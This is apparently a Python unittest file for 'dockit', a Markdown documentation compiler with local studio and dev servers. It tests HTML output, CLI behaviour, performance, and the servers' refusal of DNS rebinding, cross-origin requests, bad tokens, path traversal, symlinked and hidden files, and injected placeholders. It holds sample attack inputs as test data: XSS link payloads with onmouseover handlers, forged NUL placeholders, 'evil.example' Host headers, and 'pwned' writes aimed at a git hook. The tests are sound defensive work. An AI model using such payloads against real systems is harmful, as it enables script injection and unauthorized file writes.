        _, body = comp.compile(md)
        self.assertIn("<ul><li>outer<ul><li>mid<ul><li>leaf</li></ul></li></ul></li></ul>", body)
        self.assertIn("<ol><li>ordered one</li><li>ordered two</li></ol>", body)
        self.assertIn("<code>&lt;b&gt;literal&lt;/b&gt; *raw*</code>", body)
        self.assertIn("A &amp; B &lt; C &gt; D.", body)
        self.assertNotIn("dk-callout", body)
        self.assertIn(":::info Not a directive", body)

    def test_html_wraps_an_html_fragment(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            body = p / "body.html"
            out = p / "page.html"
            body.write_text("<h1>Wrapped Title</h1><p>Clean body.</p>", encoding="utf-8")
            r = run_cli("html", str(body), "-o", str(out))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("<title>Wrapped Title</title>", out.read_text(encoding="utf-8"))
            r = run_cli("html", str(body))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("<title>Wrapped Title</title>", (p / "body.page.html").read_text(encoding="utf-8"))
            self.assertEqual(
                body.read_text(encoding="utf-8"),
                "<h1>Wrapped Title</h1><p>Clean body.</p>",
                "without -o the page goes next to the fragment",
            )
            r = run_cli("html", str(out))
            self.assertNotEqual(r.returncode, 0, "a whole page is not a fragment: it is refused")
            self.assertIn("dockit check", r.stderr)

    def test_bench_reports_in_process_time_and_a_whole_run_with_python_start_up_separately_issue_58(self):
        r = run_cli("bench", str(SRC_SAMPLE))
        self.assertEqual(r.returncode, 0, r.stderr)
        inproc = re.search(r"in-process build \+ WCAG check : mean ([0-9.]+)ms", r.stdout)
        run = re.search(r"one `dockit html` process\s*: median ([0-9.]+)ms over (\d+) runs", r.stdout)
        self.assertIsNotNone(inproc, r.stdout)
        self.assertIsNotNone(run, r.stdout)
        self.assertGreater(float(run.group(1)), float(inproc.group(1)), "a whole run also pays for Python start-up and imports")
        self.assertGreaterEqual(int(run.group(2)), 3)
        stale_claims_that_a_run_costs_the_in_process_figure = r"~3ms|約 3ms|< 5ms|5ms 未満"
        for doc in (
            "README.md",
            "README.ja.md",
            "pyproject.toml",
            "docs/syntax.md",
            "docs/syntax.en.md",
            "skills/doc-kit/SKILL.md",
            "src/sample.md",
            "showcase/index.md",
        ):
            text = (REPO / doc).read_text(encoding="utf-8")
            self.assertNotRegex(text, stale_claims_that_a_run_costs_the_in_process_figure, doc)

    def test_performance_under_50ms(self):
        kit = BUILT_CSS.read_text(encoding="utf-8").strip()
        raw = SRC_SAMPLE.read_text(encoding="utf-8")
        samples = []
        for _ in range(3):
            t0 = time.perf_counter()
            comp = doc_kit.markdown.MarkdownCompiler(SRC_SAMPLE.parent)
            meta, body = comp.compile(raw)
            page = doc_kit.page.assemble_document(
                title=comp.h1_text or "Sample",
                lang="ja",
                body_html=body,
                kit_css=kit,
                meta=meta,
                headings=comp.headings,
            )
            probs = doc_kit.check.check_page_html(page, expected_kit=kit)
            samples.append((time.perf_counter() - t0) * 1000.0)
            self.assertEqual(probs, [])
        best_ms = min(samples)
        self.assertLess(best_ms, 50.0, f"Best of 3 build+check took {best_ms:.2f}ms (budget: < 50ms)")


def end_of_quoted_string(text: str, opening_quote_at: int) -> int:
    quote = text[opening_quote_at]
    i = opening_quote_at + 1
    while i < len(text):
        if text[i] == "\\":
            i += 2
            continue
        if text[i] == quote:
            return i + 1
        i += 1
    return len(text)


def end_of_js_comment(text: str, i: int):
    if text.startswith("//", i):
        line_end = text.find("\n", i + 2)
        return len(text) if line_end == -1 else line_end + 1
    if text.startswith("/*", i):
        comment_end = text.find("*/", i + 2)
        return len(text) if comment_end == -1 else comment_end + 2
    return None


def index_of_the_top_level_colon(entry: str) -> int:
    depth = 0
    quote = None
    for idx, ch in enumerate(entry):
        if quote is not None:
            closes_the_quote = ch == quote and (idx == 0 or entry[idx - 1] != "\\")
            quote = None if closes_the_quote else quote
            continue
        if ch in ("'", '"', "`"):
            quote = ch
        elif ch in "({[":
            depth += 1
        elif ch in ")}]":
            depth = max(0, depth - 1)
        elif ch == ":" and depth == 0:
            return idx
    return -1


def record_a_workflow_step_key(steps: list, items_at: int, line: str):
    m = re.fullmatch(r"(\s*)(- )?([\w-]+): ?(.*)", line)
    if not m:
        return None
    indent, dash, key, value = m.groups()
    if dash and len(indent) == items_at:
        steps.append({"name": None, "run": None})
    if len(indent) + len(dash or "") != items_at + 2 or key not in ("name", "run"):
        return None
    if value in ("|", ">"):
        steps[-1][key] = ""
        return items_at + 2
    steps[-1][key] = value.strip()
    return None


def write_a_wheel_holding(path: pathlib.Path, names):
    with zipfile.ZipFile(path, "w") as zf:
        for name in names:
            zf.writestr(name, "x")


def write_an_sdist_holding(path: pathlib.Path, top_dir: str, names):
    with tarfile.open(path, "w:gz") as tf:
        for name in names:
            tf.addfile(tarfile.TarInfo(top_dir + name), io.BytesIO(b""))


def read_lines_until_the_url_after_at_most_a_rebuilt_line(stream) -> str:
    seen = ""
    for _ in range(3):
        seen += stream.readline()
        if "http://" in seen:
            break
    return seen


def read_terminal_output_ready_within(master: int, seconds: float):
    if not select.select([master], [], [], seconds)[0]:
        return None
    try:
        return os.read(master, 4096)
    except OSError:
        return b""


def drain_terminal_output(master: int, seen: bytearray):
    chunk = read_terminal_output_ready_within(master, 0.2)
    while chunk:
        seen.extend(chunk)
        chunk = read_terminal_output_ready_within(master, 0.2)


def keeps_history_of_or_proves_removal_of_old_spellings(rel: str) -> bool:
    release_notes = rel == "CHANGELOG.md" or rel.startswith("docs/release-notes/")
    tests = rel.startswith("tests/")
    return release_notes or tests


def read_text_or_empty_if_unreadable(path: pathlib.Path) -> str:
    try:
        return path.read_text(encoding="utf-8")
    except (UnicodeDecodeError, OSError):
        return ""


class EventHandlerAndMarkupInHrefCollector(html.parser.HTMLParser):
    def __init__(self):
        super().__init__()
        self.bad_events = []
        self.bad_hrefs = []

    def handle_starttag(self, tag, attrs):
        for k, v in attrs:
            kl = (k or "").lower()
            if kl.startswith("on"):
                self.bad_events.append((tag, k, v))
            if kl == "href" and v and "<" in v:
                self.bad_hrefs.append((tag, v))


class LoopbackHttpClient:
    def __init__(self, port: int):
        self.port = port

    def request(self, method: str, path: str, headers: dict, body: bytes = b""):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=5)
        try:
            conn.putrequest(method, path, skip_host=True)
            for k, v in headers.items():
                conn.putheader(k, v)
            conn.endheaders(body)
            resp = conn.getresponse()
            return resp.status, {k.lower(): v for k, v in resp.getheaders()}, resp.read()
        finally:
            conn.close()


class TestStudioServerSecurity(unittest.TestCase):
    def _raw_request(self, port: int, payload: bytes):
        with socket.create_connection(("127.0.0.1", port), timeout=5) as sock:
            sock.sendall(payload)
            raw = b"".join(iter(lambda: sock.recv(4096), b""))
        head, _, body = raw.partition(b"\r\n\r\n")
        lines = head.decode("latin-1").split("\r\n")
        status = int(lines[0].split(" ", 2)[1])
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip().lower()] = v.strip()
        return status, headers, body

    def test_studio_server_enforces_origin_host_token_and_md_scope(self):
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td).resolve()
            ws = self._make_studio_workspace(root)
            self.addCleanup(ws.outside.unlink, missing_ok=True)
            self._assert_studio_refuses_an_unsafe_active_file(root, ws)
            server, ws.token = doc_kit.studio.make_studio_server(root, port=0)
            ws.port = server.server_address[1]
            ws.good_host = f"127.0.0.1:{ws.port}"
            ws.good_origin = f"http://127.0.0.1:{ws.port}"
            ws.auth_hdrs = {"Host": ws.good_host, "Origin": ws.good_origin, "X-Dockit-Token": ws.token}
            ws.request = LoopbackHttpClient(ws.port).request
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()
            try:
                self._assert_studio_page_is_hardened_and_refuses_rebinding_and_cors(ws)
                self._assert_studio_api_refuses_missing_wrong_or_non_ascii_tokens_and_foreign_hosts(ws)
                self._assert_studio_lists_only_visible_non_symlink_markdown(ws)
                self._assert_studio_reads_listed_markdown_and_nothing_else(ws)
                self._assert_studio_post_refuses_cross_origin_bad_token_and_text_plain(ws)
                self._assert_studio_post_refuses_missing_non_numeric_negative_or_oversized_content_length(ws)
                self._assert_studio_post_refuses_malformed_json_wrong_types_and_lone_surrogates_without_truncating(ws)
                self._assert_studio_post_refuses_every_path_but_an_existing_visible_markdown_file(ws)
                self._assert_studio_post_updates_existing_md_and_markdown(ws)
            finally:
                server.shutdown()
                server.server_close()
                thread.join(timeout=5)

    def _make_studio_workspace(self, root: pathlib.Path) -> types.SimpleNamespace:
        ws = types.SimpleNamespace()
        ws.outside = root.parent / f"dockit-outside-{os.getpid()}.md"
        ws.outside.write_text("# Outside\n", encoding="utf-8")
        ws.note = root / "notes.md"
        ws.note.write_text("# Notes\n", encoding="utf-8")
        ws.alt = root / "guide.markdown"
        ws.alt.write_text("# Guide\n", encoding="utf-8")
        ws.makefile = root / "Makefile"
        ws.makefile.write_text("all:\n\techo ok\n", encoding="utf-8")
        ws.hidden_dir = root / ".hidden"
        ws.hidden_dir.mkdir()
        ws.hidden_md = ws.hidden_dir / "secret.md"
        ws.hidden_md.write_text("# Secret\n", encoding="utf-8")
        ws.dot_md = root / ".env.md"
        ws.dot_md.write_text("# Dot\n", encoding="utf-8")
        hook_dir = root / ".githooks"
        hook_dir.mkdir()
        ws.hook = hook_dir / "pre-commit"
        ws.hook.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        ws.sub = root / "sub"
        ws.sub.mkdir()
        upper_target = root / "TARGET"
        upper_target.mkdir()
        ws.upper_target_md = upper_target / "out.md"
        ws.upper_target_md.write_text("# Build\n", encoding="utf-8")
        ws.sym_md = root / "link.md"
        ws.sym_md.symlink_to(ws.note)
        ws.sym_dir = root / "link_dir"
        ws.sym_dir.symlink_to(ws.hidden_dir)
        return ws

    def _assert_studio_refuses_an_unsafe_active_file(self, root, ws):
        for bad_active in (ws.makefile, ws.dot_md, ws.hidden_md, ws.sym_md):
            with self.assertRaises(ValueError):
                doc_kit.studio.make_studio_server(root, active_file=bad_active, port=0)

    def _assert_studio_page_is_hardened_and_refuses_rebinding_and_cors(self, ws):
        st, hdrs, body = ws.request("GET", "/", {"Host": ws.good_host})
        self.assertEqual(st, 200)
        self.assertIn(f'<meta name="dk-studio-token" content="{ws.token}">', body.decode("utf-8"))
        self.assertEqual(hdrs.get("content-security-policy"), "frame-ancestors 'none'")
        self.assertEqual(hdrs.get("x-frame-options"), "DENY")
        self.assertEqual(hdrs.get("x-content-type-options"), "nosniff")
        self.assertEqual(hdrs.get("cache-control"), "no-store")
        st, _, _ = ws.request("GET", "/", {"Host": f"evil.example:{ws.port}"})
        self.assertEqual(st, 403, "DNS rebinding on GET / is refused")
        st, hdrs, _ = ws.request("OPTIONS", "/__api/file", {"Host": ws.good_host, "Origin": "https://evil.example"})
        self.assertEqual(st, 405)
        self.assertNotIn("access-control-allow-origin", hdrs, "OPTIONS never grants CORS")

    def _assert_studio_api_refuses_missing_wrong_or_non_ascii_tokens_and_foreign_hosts(self, ws):
        for bad_hdrs in (
            {"Host": ws.good_host},
            {"Host": ws.good_host, "X-Dockit-Token": "wrong-token"},
            {"Host": ws.good_host, "X-Dockit-Token": "é"},
            {"Host": f"evil.example:{ws.port}", "X-Dockit-Token": ws.token},
            {"Host": ws.good_host, "Origin": "https://evil.example", "X-Dockit-Token": ws.token},
            {"Host": ws.good_host, "Origin": "null", "X-Dockit-Token": ws.token},
        ):
            st, _, _ = ws.request("GET", "/__api/files", bad_hdrs)
            self.assertEqual(st, 403, f"expected 403 for {bad_hdrs}")

    def _assert_studio_lists_only_visible_non_symlink_markdown(self, ws):
        st, _, body = ws.request("GET", "/__api/files", ws.auth_hdrs)
        self.assertEqual(st, 200)
        listed = {item["name"] for item in json.loads(body.decode("utf-8"))["files"]}
        self.assertEqual(listed, {"notes.md", "guide.markdown"})

    def _assert_studio_reads_listed_markdown_and_nothing_else(self, ws):
        for ok_p, expected_txt in ((ws.note, "# Notes\n"), (ws.alt, "# Guide\n")):
            st, _, body = ws.request("GET", "/__api/file?path=" + urllib.parse.quote(str(ok_p)), ws.auth_hdrs)
            self.assertEqual(st, 200)
            self.assertEqual(body.decode("utf-8"), expected_txt)
        for bad_p in (
            str(ws.makefile),
            str(ws.hidden_md),
            str(ws.dot_md),
            str(ws.hook),
            str(ws.sym_md),
            str(ws.sym_dir / "secret.md"),
            str(ws.upper_target_md),
            str(ws.outside),
            "notes.md",
            str(ws.note.parent / "notes.md\x00.txt"),
            str(ws.sub),
        ):
            st, _, _ = ws.request("GET", "/__api/file?path=" + urllib.parse.quote(bad_p), ws.auth_hdrs)
            self.assertEqual(st, 403, f"GET should reject {bad_p!r}")

    def _assert_studio_post_refuses_cross_origin_bad_token_and_text_plain(self, ws):
        payload = json.dumps({"path": str(ws.note), "content": "# Updated\n"}).encode("utf-8")
        json_with_length = {"Content-Type": "application/json", "Content-Length": str(len(payload))}
        for refused_headers in (
            {"Host": ws.good_host, "Origin": "https://evil.example", "X-Dockit-Token": ws.token, **json_with_length},
            {"Host": ws.good_host, "Origin": "null", "X-Dockit-Token": ws.token, **json_with_length},
            {"Host": ws.good_host, "X-Dockit-Token": "é", **json_with_length},
        ):
            st, _, _ = ws.request("POST", "/__api/file", refused_headers, payload)
            self.assertEqual(st, 403, f"POST should be refused with {refused_headers}")
        st, _, _ = ws.request(
            "POST",
            "/__api/file",
            {**ws.auth_hdrs, "Content-Type": "text/plain", "Content-Length": str(len(payload))},
            payload,
        )
        self.assertEqual(st, 415)
        self.assertEqual(ws.note.read_text(encoding="utf-8"), "# Notes\n")

    def _assert_studio_post_refuses_missing_non_numeric_negative_or_oversized_content_length(self, ws):
        for cl_line, expected_status in (
            (b"", 400),
            (b"Content-Length: abc\r\n", 400),
            (b"Content-Length: -1\r\n", 400),
            (f"Content-Length: {doc_kit.studio._STUDIO_MAX_POST_BYTES + 1}\r\n".encode("ascii"), 413),
            (b"Content-Length: " + (b"9" * 5000) + b"\r\n", 413),
        ):
            raw_req = (
                b"POST /__api/file HTTP/1.1\r\n"
                + f"Host: {ws.good_host}\r\n".encode("ascii")
                + f"Origin: {ws.good_origin}\r\n".encode("ascii")
                + f"X-Dockit-Token: {ws.token}\r\n".encode("ascii")
                + b"Content-Type: application/json\r\n"
                + cl_line
                + b"Connection: close\r\n\r\n"
            )
            st, _, _ = self._raw_request(ws.port, raw_req)
            self.assertEqual(st, expected_status, f"failed for {cl_line!r}")

    def _assert_studio_post_refuses_malformed_json_wrong_types_and_lone_surrogates_without_truncating(self, ws):
        surrogate_body = ('{"path":' + json.dumps(str(ws.note)) + ',"content":"keep \\ud800 me"}').encode("utf-8")
        for bad_body in (
            b"{bad json",
            b"[]",
            json.dumps({"path": 123, "content": "x"}).encode("utf-8"),
            surrogate_body,
        ):
            st, _, _ = ws.request(
                "POST",
                "/__api/file",
                {**ws.auth_hdrs, "Content-Type": "application/json", "Content-Length": str(len(bad_body))},
                bad_body,
            )
            self.assertEqual(st, 400)
        self.assertEqual(ws.note.read_text(encoding="utf-8"), "# Notes\n")

    def _assert_studio_post_refuses_every_path_but_an_existing_visible_markdown_file(self, ws):
        new_md = ws.note.parent / "new-file.md"
        for bad_target in (
            str(ws.makefile),
            str(ws.hook),
            str(ws.hidden_md),
            str(ws.dot_md),
            str(ws.sym_md),
            str(ws.sym_dir / "secret.md"),
            str(ws.upper_target_md),
            str(ws.sub),
            str(new_md),
            str(ws.outside),
            "notes.md",
        ):
            body_bytes = json.dumps({"path": bad_target, "content": "pwned"}).encode("utf-8")
            st, _, _ = ws.request(
                "POST",
                "/__api/file",
                {**ws.auth_hdrs, "Content-Type": "application/json", "Content-Length": str(len(body_bytes))},
                body_bytes,
            )
            self.assertEqual(st, 403, f"POST should reject {bad_target!r}")
        self.assertFalse(new_md.exists())
        self.assertEqual(ws.hook.read_text(encoding="utf-8"), "#!/bin/sh\nexit 0\n")
        self.assertEqual(ws.makefile.read_text(encoding="utf-8"), "all:\n\techo ok\n")

    def _assert_studio_post_updates_existing_md_and_markdown(self, ws):
        for ok_p, new_txt in ((ws.note, "# Updated Notes\n"), (ws.alt, "# Updated Guide\n")):
            body_bytes = json.dumps({"path": str(ok_p), "content": new_txt}).encode("utf-8")
            st, _, resp_body = ws.request(
                "POST",
                "/__api/file",
                {**ws.auth_hdrs, "Content-Type": "application/json", "Content-Length": str(len(body_bytes))},
                body_bytes,
            )
            self.assertEqual(st, 200)
            self.assertEqual(json.loads(resp_body.decode("utf-8")), {"ok": True})
            self.assertEqual(ok_p.read_text(encoding="utf-8"), new_txt)

    def _dev_page(self, port: int) -> str:
        req = f"GET / HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n".encode("ascii")
        return self._raw_request(port, req)[2].decode("utf-8")

    def _wait_until_the_dev_page_shows(self, port: int, text: str) -> str:
        deadline = time.monotonic() + 5.0
        while time.monotonic() < deadline:
            body = self._dev_page(port)
            if text in body:
                return body
            time.sleep(0.02)
        self.fail(f"page never showed {text!r}")

    def test_dev_server_survives_a_bad_save_shows_the_error_in_the_page_and_reloads_on_the_next_good_save_issue_75(self):
        with tempfile.TemporaryDirectory() as td:
            md_path = pathlib.Path(td) / "live.md"
            md_path.write_bytes(b"# Broken \xff\xfe start\n")
            server, stop_event, watcher = doc_kit.dev.make_dev_server(md_path, port=0, poll_interval=0.02, quiet=True)
            port = server.server_address[1]
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()
            try:
                first = self._wait_until_the_dev_page_shows(port, "dockit preview: build failed")
                self.assertIn("UnicodeDecodeError", first)
                self.assertIn("/__events", first, "the error page still reloads on the next save")
                md_path.write_text("# Fixed v2\n", encoding="utf-8")
                self._wait_until_the_dev_page_shows(port, "Fixed v2")
                md_path.write_bytes(b"# Broken again \xff\n")
                self._wait_until_the_dev_page_shows(port, "dockit preview: build failed")
                md_path.write_text("# Fixed v3\n", encoding="utf-8")
                self._wait_until_the_dev_page_shows(port, "Fixed v3")
                self.assertTrue(watcher.is_alive(), "the watcher thread outlives bad saves")
            finally:
                stop_event.set()
                server.shutdown()
                server.server_close()
                watcher.join(timeout=2)

    def test_dev_server_enforces_host_origin_and_streams_reload(self):
        with tempfile.TemporaryDirectory() as td:
            md_path = pathlib.Path(td) / "live.md"
            md_path.write_text("# Dev v1\n\nInitial body.\n", encoding="utf-8")
            server, stop_event, watcher = doc_kit.dev.make_dev_server(md_path, port=0, poll_interval=0.02, quiet=True)
            port = server.server_address[1]
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()
            try:
                self._assert_dev_page_has_live_reload_and_framing_guards(port)
                self._assert_dev_server_refuses_non_loopback_host_or_origin_on_page_and_events(port)
                self._assert_dev_events_stream_reload_after_an_edit_within_a_bounded_wait(port, md_path)
                st2, _, body2 = self._raw_request(
                    port,
                    f"GET / HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n".encode("ascii"),
                )
                self.assertEqual(st2, 200)
                self.assertIn("Dev v2 Updated", body2.decode("utf-8"))
            finally:
                stop_event.set()
                server.shutdown()
                server.server_close()
                thread.join(timeout=5)
                watcher.join(timeout=5)
            self.assertFalse(thread.is_alive())
            self.assertFalse(watcher.is_alive())

    def _assert_dev_page_has_live_reload_and_framing_guards(self, port: int):
        st, hdrs, body = self._raw_request(
            port,
            f"GET / HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n".encode("ascii"),
        )
        self.assertEqual(st, 200)
        self.assertEqual(hdrs.get("x-frame-options"), "DENY")
        self.assertEqual(hdrs.get("content-security-policy"), "frame-ancestors 'none'")
        html_v1 = body.decode("utf-8")
        self.assertIn("Dev v1", html_v1)
        self.assertIn("/__events", html_v1)

    def _assert_dev_server_refuses_non_loopback_host_or_origin_on_page_and_events(self, port: int):
        for req in (
            b"GET / HTTP/1.1\r\nHost: evil.example\r\nConnection: close\r\n\r\n",
            b"GET / HTTP/1.1\r\nConnection: close\r\n\r\n",
            f"GET / HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nOrigin: https://evil.example\r\nConnection: close\r\n\r\n".encode("ascii"),
            b"GET /__events HTTP/1.1\r\nHost: evil.example\r\nConnection: close\r\n\r\n",
            f"GET /__events HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nOrigin: https://evil.example\r\nConnection: close\r\n\r\n".encode(
                "ascii"
            ),
        ):
            st_bad, _, body_bad = self._raw_request(port, req)
            self.assertEqual(st_bad, 403, f"expected 403 for {req!r}")
            self.assertNotIn(b"Dev v1", body_bad)
        st_opt, _, _ = self._raw_request(
            port,
            f"OPTIONS / HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n".encode("ascii"),
        )
        self.assertEqual(st_opt, 405)

    def _receive_until(self, sock, marker: bytes, received: bytes, deadline: float, waiting_for: str) -> bytes:
        while marker not in received:
            self.assertLess(time.monotonic(), deadline, f"timed out waiting for {waiting_for}")
            chunk = sock.recv(4096)
            self.assertTrue(chunk, f"SSE connection closed before {waiting_for}")
            received += chunk
        return received

    def _assert_dev_events_stream_reload_after_an_edit_within_a_bounded_wait(self, port: int, md_path: pathlib.Path):
        with socket.create_connection(("127.0.0.1", port), timeout=5) as sse:
            sse.sendall(f"GET /__events HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nOrigin: http://127.0.0.1:{port}\r\n\r\n".encode("ascii"))
            deadline = time.monotonic() + 5.0
            buf = self._receive_until(sse, b"\r\n\r\n", b"", deadline, "SSE headers")
            head_part, _, rest = buf.partition(b"\r\n\r\n")
            head_text = head_part.decode("latin-1")
            self.assertIn("200", head_text.splitlines()[0])
            self.assertIn("text/event-stream", head_text.lower())
            md_path.write_text("# Dev v2 Updated\n\nReloaded body.\n", encoding="utf-8")
            st_stat = md_path.stat()
            os.utime(md_path, ns=(st_stat.st_atime_ns, st_stat.st_mtime_ns + 1_000_000_000))
            self._receive_until(sse, b"data: reload\n\n", rest, deadline, "SSE reload event")


class TestStudioBundler(unittest.TestCase):
    def _fake_studio(self, root: pathlib.Path, modules, files) -> pathlib.Path:
        studio = root / "studio"
        (studio / "js").mkdir(parents=True)
        (studio / "styles").mkdir()
        (studio / "styles" / "studio.css").write_text("body { color: red; }", encoding="utf-8")
        (studio / "index.html").write_text(
            '<html><head><meta name=t content="__STUDIO_TOKEN__"><style>__STUDIO_CSS__</style></head><body>'
            '<script type="text/plain">__KIT_CSS__</script><script type="text/plain">__KIT_JS__</script>'
            "<script>__STUDIO_JS__</script></body></html>",
            encoding="utf-8",
        )
        (studio / "js" / "manifest.json").write_text(json.dumps({"modules": modules}), encoding="utf-8")
        for name, src in files.items():
            (studio / "js" / name).write_text(src, encoding="utf-8")
        return studio

    def test_repo_manifest_lists_every_studio_script_once(self):
        js_dir = REPO / "doc_kit" / "studio" / "js"
        modules = json.loads((js_dir / "manifest.json").read_text(encoding="utf-8"))["modules"]
        self.assertEqual(
            sorted(modules), sorted(p.name for p in js_dir.glob("*.js")), "every studio/js/*.js must be in manifest.json, and only those"
        )
        self.assertEqual(doc_kit.studio._studio_js_modules(REPO / "doc_kit" / "studio"), modules)
        self.assertEqual(modules[0], "state.js", "state.js declares the shared DOM refs and must load first")
        self.assertEqual(modules[-1], "app.js", "app.js runs the startup bootstrap and must load last")

    def test_bundle_follows_manifest_order_and_fills_placeholders_in_one_pass(self):
        with tempfile.TemporaryDirectory() as td:
            studio = self._fake_studio(
                pathlib.Path(td),
                ["b.js", "a.js"],
                {"a.js": "const A = '__KIT_CSS__ and __STUDIO_TOKEN__';\n", "b.js": "const B = '</script>';\n"},
            )
            with unittest.mock.patch.object(doc_kit.studio, "_resolve_studio_dir", return_value=studio):
                out = doc_kit.studio._build_playground_html(studio_token='tok"en')
            self.assertLess(out.index("// --- b.js ---"), out.index("// --- a.js ---"))
            self.assertIn("const A = '__KIT_CSS__ and __STUDIO_TOKEN__';", out, "placeholder text inside an inlined script must survive")
            self.assertIn("const B = '<\\/script>';", out)
            self.assertIn('content="tok&quot;en"', out)
            self.assertNotRegex(out.split("<script>", 1)[0], r"__(STUDIO|KIT)_[A-Z]+__")

    def test_broken_manifest_raises_asset_error_and_cli_exits_cleanly(self):
        cases = {
            "missing": None,
            "not json": "{",
            "empty": json.dumps({"modules": []}),
            "path escape": json.dumps({"modules": ["../x.js"]}),
            "duplicate": json.dumps({"modules": ["a.js", "a.js"]}),
            "missing file": json.dumps({"modules": ["a.js", "gone.js"]}),
        }
        for label, manifest in cases.items():
            self._assert_a_broken_manifest_is_refused(label, manifest)

    @staticmethod
    def _use_studio_dir(studio: pathlib.Path):
        return unittest.mock.patch.object(doc_kit.studio, "_resolve_studio_dir", return_value=studio)

    @staticmethod
    def _replace_manifest(manifest_path: pathlib.Path, manifest):
        if manifest is None:
            manifest_path.unlink()
            return
        manifest_path.write_text(manifest, encoding="utf-8")

    def _assert_a_broken_manifest_is_refused(self, label, manifest):
        with self.subTest(label), tempfile.TemporaryDirectory() as td:
            studio = self._fake_studio(pathlib.Path(td), ["a.js"], {"a.js": "1;\n"})
            self._replace_manifest(studio / "js" / "manifest.json", manifest)
            with self._use_studio_dir(studio), self.assertRaises(doc_kit.studio.StudioAssetError):
                doc_kit.studio._build_playground_html()
            with self._use_studio_dir(studio), self.assertRaises(SystemExit) as cm:
                doc_kit.studio.cmd_playground(unittest.mock.Mock(out=str(pathlib.Path(td) / "pg.html")))
            self.assertIn("dockit playground:", str(cm.exception.code))

    def test_studio_server_rebundles_on_each_page_load(self):
        with tempfile.TemporaryDirectory() as td:
            tdp = pathlib.Path(td)
            studio = self._fake_studio(tdp, ["a.js"], {"a.js": "const VERSION = 'one';\n"})
            root = tdp / "docs"
            root.mkdir()
            (root / "a.md").write_text("# A\n", encoding="utf-8")
            with self._use_studio_dir(studio):
                self._assert_each_page_load_bundles_the_current_studio_scripts(studio, root)

    def _assert_each_page_load_bundles_the_current_studio_scripts(self, studio: pathlib.Path, root: pathlib.Path):
        server, token = doc_kit.studio.make_studio_server(root, port=0)
        port = server.server_address[1]
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()

        def get_page():
            status, _, body = LoopbackHttpClient(port).request("GET", "/", {"Host": f"127.0.0.1:{port}"})
            return status, body.decode("utf-8")

        try:
            status, body = get_page()
            self.assertEqual(status, 200)
            self.assertIn("const VERSION = 'one';", body)
            self.assertIn(token, body)
            (studio / "js" / "a.js").write_text("const VERSION = 'two';\n", encoding="utf-8")
            status, body = get_page()
            self.assertEqual(status, 200)
            self.assertIn("const VERSION = 'two';", body, "a reload must pick up edited Studio scripts")
            (studio / "js" / "a.js").unlink()
            status, body = get_page()
            self.assertEqual(status, 500)
            self.assertIn("Studio JS asset not found", body)
        finally:
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)


class TestPlaceholderInjectionDefense(unittest.TestCase):
    def _assert_safe_html(self, html_text: str):
        self.assertNotIn("\x00", html_text)
        self.assertNotIn("\\u0000", html_text)
        chk = EventHandlerAndMarkupInHrefCollector()
        chk.feed(html_text)
        self.assertEqual(chk.bad_events, [], f"unexpected event handler attributes: {chk.bad_events}")
        self.assertEqual(chk.bad_hrefs, [], f"unexpected HTML inside href: {chk.bad_hrefs}")

    def test_python_compiler_and_confluence_block_nul_and_nested_placeholder_injection(self):
        with tempfile.TemporaryDirectory() as td:
            base = pathlib.Path(td)
            local_svg_with_a_forged_nul_placeholder = base / "nul.svg"
            local_svg_with_a_forged_nul_placeholder.write_text("<svg><text>\x00INL0\x00</text></svg>", encoding="utf-8")

            cases = {
                "forged NUL placeholder targeting the preceding link": "[a](u onmouseover=window.onerror=alert;throw+1 z) [b](\x00INL0\x00)",
                "out-of-range and 5000-digit forged placeholders": "test \x00INL999\x00 and \x00INL" + ("9" * 5000) + "\x00",
                "NUL-free nested image inside a link URL": "[x](![a](q onmouseover=window.onerror=alert;throw+1 z))",
                "NUL-free code or kbd inside a link URL becomes #": "[docs](https://e.com/`a`/b) and [x]([[a]] onmouseover=alert(1))",
                "NUL-free inline code inside an image target does not crash lstat": "t ![alt](`a` x)",
                "glossary term colliding with the placeholder token": ":::glossary\n- INL0: token\n:::\n\nUse `code` when INL0 appears.",
                "4-level nesting restores completely": "[x [[{`c`|b}]] y](https://example.com)",
                "tip with nested kbd in label and desc": '[ [[a]] onmouseover=1]{tip="d [[k]]"}',
                "local SVG with an embedded NUL": "`code` ![svg](nul.svg)",
                "legitimate nested code in a link label": "[`code`](https://example.com)",
            }

            for md in cases.values():
                comp = doc_kit.markdown.MarkdownCompiler(base)
                _meta, body = comp.compile(md)
                self._assert_safe_html(body)
                payload_json = json.dumps(comp.terms_payload, ensure_ascii=False)
                self.assertNotIn("\x00", payload_json)
                self.assertNotIn("\\u0000", payload_json)

                cf = doc_kit.confluence.markdown_to_confluence(md)
                self._assert_safe_html(cf)

            comp_m1 = doc_kit.markdown.MarkdownCompiler(base)
            _, body_m1 = comp_m1.compile(":::glossary\n- INL0: token\n:::\n\nUse `code` when INL0 appears.")
            self.assertIn("<code>code</code>", body_m1)
            self.assertIn('data-term="glossary-inl0"', body_m1)

            comp_m2 = doc_kit.markdown.MarkdownCompiler(base)
            _, body_m2 = comp_m2.compile("[x [[{`c`|b}]] y](https://example.com)")
            self.assertIn("<code>c</code>", body_m2)
            self.assertIn("<ruby>", body_m2)
            self.assertIn('<kbd class="dk-kbd">', body_m2)
            self.assertIn('href="https://example.com"', body_m2)

            comp_m3 = doc_kit.markdown.MarkdownCompiler(base)
            _, body_m3 = comp_m3.compile('[ [[a]] onmouseover=1]{tip="d [[k]]"}')
            self.assertNotIn("<kbd", comp_m3.terms_payload["tip-1"]["title"])
